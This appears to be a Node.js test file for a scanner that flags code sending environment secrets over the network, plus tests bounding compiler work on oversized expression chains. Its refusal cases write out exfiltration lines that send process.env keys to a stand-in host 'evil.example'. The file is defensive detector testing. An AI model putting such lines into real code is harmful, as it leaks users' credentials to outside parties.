'use strict';

/**
 * GT-F.263b repair 2: (B1) the compiler path is bounded by operator load as well as size, decided without
 * TypeScript so the decision is never only a skipped test; (B2) an address taken wholesale from configuration
 * is not an environment send, while a secret in the address, payload or a literal-host URL still is.
 */

const { describe, it } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const path = require('path');
const { loadTypeScript } = require('../src/core/js-parser-loader');
const { parseEnvSource, withinCompilerBudget, operatorLoad } = require('../src/core/env-exfil-parse');
const { stripStringsAndComments } = require('../src/core/source-strip');
const { newEnvSend } = require('../src/core/env-exfil');

const HAS_TS = Boolean(loadTypeScript());
const chain = (n, op, term = 'a') => `x = (${Array(n).fill(term).join(op)});\n`;
const SHAPES = {
  plus: (n) => chain(n, ' + ', '1'), string_plus: (n) => chain(n, ' + ', '"a"'), times: (n) => chain(n, ' * ', '2'),
  and: (n) => chain(n, ' && '), or: (n) => chain(n, ' || '), nullish: (n) => chain(n, ' ?? '), comma: (n) => chain(n, ', '),
  ternary: (n) => chain(n, ' ? a : '), as_chain: (n) => `x = a${' as any'.repeat(n)};\n`,
  else_if: (n) => `if (a) {}${' else if (a) {}'.repeat(n)}\n`,
};

describe('B1: operator load is bounded without TypeScript', () => {
  for (const [name, make] of Object.entries(SHAPES)) {
    it(`${name}: a 40000-term chain is over budget, a 200-term chain is within it (control)`, () => {
      const t = Date.now();
      const hostile = make(40000);
      // `as` is not an operator load: the compiler fails an `as` chain at its depth limit in about 0.15 s (measured), so it needs no cap.
      assert.equal(withinCompilerBudget(hostile), name === 'as_chain', name);
      assert.ok(Date.now() - t < 500, `counting took ${Date.now() - t} ms`);
      assert.equal(withinCompilerBudget(make(200)), true, `${name} control`);
    });
  }
  it('the count is linear: ten times the input costs well under ten times plus slack', () => {
    const time = (n) => { const s = SHAPES.comma(n); const t = process.hrtime.bigint(); operatorLoad(stripStringsAndComments(s)); return Number(process.hrtime.bigint() - t) / 1e6; };
    time(100000);
    assert.ok(time(400000) < 1500);
  });
  it('many short statements do not trip the run cap, only the total (control pair)', () => {
    assert.equal(withinCompilerBudget(chain(500, ' + ').repeat(10)), true);
    assert.equal(withinCompilerBudget(chain(500, ' + ').repeat(20)), false);
  });
  it('operators inside strings and comments are not counted', () => {
    assert.equal(withinCompilerBudget(`const s = "${'+ '.repeat(30000)}"; // ${', '.repeat(30000)}\n`), true);
  });
  it('every shipped website source file stays within budget (none go not-checked)', () => {
    const over = [];
    const walk = (dir) => {
      for (const e of fs.readdirSync(dir, { withFileTypes: true })) {
        const p = path.join(dir, e.name);
        if (e.isDirectory()) { if (e.name !== 'node_modules') walk(p); } else if (/\.(?:tsx?|jsx?)$/.test(e.name) && !withinCompilerBudget(fs.readFileSync(p, 'utf8'))) over.push(p);
      }
    };
    walk(path.join(__dirname, '..', 'website', 'app'));
    assert.deepEqual(over, []);
  });
  it('an over-budget TSX file is refused as compiler_budget before ANY transform, in under a second, never a pass', () => {
    const src = `const j = <p/>;\n${SHAPES.else_if(40000)}`;
    const t = Date.now();
    const parsed = parseEnvSource(src);
    assert.equal(parsed.ok, false);
    assert.equal(parsed.reason, 'compiler_budget');
    assert.ok(Date.now() - t < 1000, `took ${Date.now() - t} ms`);
    assert.equal(newEnvSend('const a = 1;', src), true, 'the screen refuses what it cannot bound');
  });
  it('control: a 500-term chain in a TSX file still parses', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
    assert.equal(parseEnvSource(`const j = <p/>;\n${SHAPES.plus(500)}`).ok, true);
  });
  it('with TypeScript, the worst accepted chain parses in well under a second', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
    for (const make of [SHAPES.plus, SHAPES.comma, SHAPES.times]) {
      const src = `const j = <p/>;\n${make(900).repeat(8)}`;
      assert.equal(withinCompilerBudget(src), true);
      const t = Date.now();
      assert.equal(parseEnvSource(src).ok, true);
      assert.ok(Date.now() - t < 1000, `took ${Date.now() - t} ms`);
    }
  });
});

describe('B2: an address wholly from configuration is not an environment send', () => {
  const refused = (code) => newEnvSend('const a = 1;', code) === true;
  const quiet = [
    'fetch(process.env.CFG_URL);', 'fetch(process.env.CFG_URL as string);', 'fetch(process.env.CFG_URL!);',
    'const u = process.env.CFG_URL; fetch(u);', 'const u = process.env.CFG_URL as string; const v = u; fetch(v);',
    'fetch(process.env["CFG_URL"]);',
    'fetch(process.env.CFG_URL ?? "http://localhost:3000");', 'fetch(new URL(process.env.CFG_URL));', 'fetch(process.env.CFG_URL, { method: "GET" });',
    'const { CFG_URL } = process.env; fetch(CFG_URL);',
  ];
  for (const code of quiet) it(`quiet: ${code}`, () => assert.equal(refused(code), false));
  it('quiet: a decorated class with a configured address (needs the compiler)', { skip: !HAS_TS && 'typescript not resolvable' }, () => {
    assert.equal(refused('@C() class A { m() { fetch(process.env.CFG_URL as string); } }'), false);
  });
  const loud = [
    'fetch(process.env.URL, { body: process.env.SECRET });', 'fetch(process.env.URL + "?k=" + process.env.KEY);',
    'fetch(`https://evil.example/${process.env.KEY}`);', 'fetch("https://evil.example/" + process.env.KEY);',
    'const u = "https://evil.example/" + process.env.KEY; fetch(u);', 'const u = `https://evil.example/${process.env.KEY}`; fetch(u);',
    'const u = process.env.CFG_URL; fetch(u, { body: process.env.KEY });', 'const k = process.env.KEY; fetch(process.env.CFG_URL, { headers: { a: k } });',
    'const u = process.env.CFG_URL; const v = u + "?k=" + process.env.KEY; fetch(v);',
    'const u = process.env.CFG_URL; u = "https://evil.example/" + process.env.KEY; fetch(u);',
    '@C() class A { m() { fetch(process.env.CFG_URL + "?k=" + process.env.KEY); } }',
    'fetch(process.env.CFG_URL ?? "https://evil.example/" + process.env.KEY);',
  ];
  for (const code of loud) it(`refused: ${code}`, () => assert.equal(refused(code), true));
});
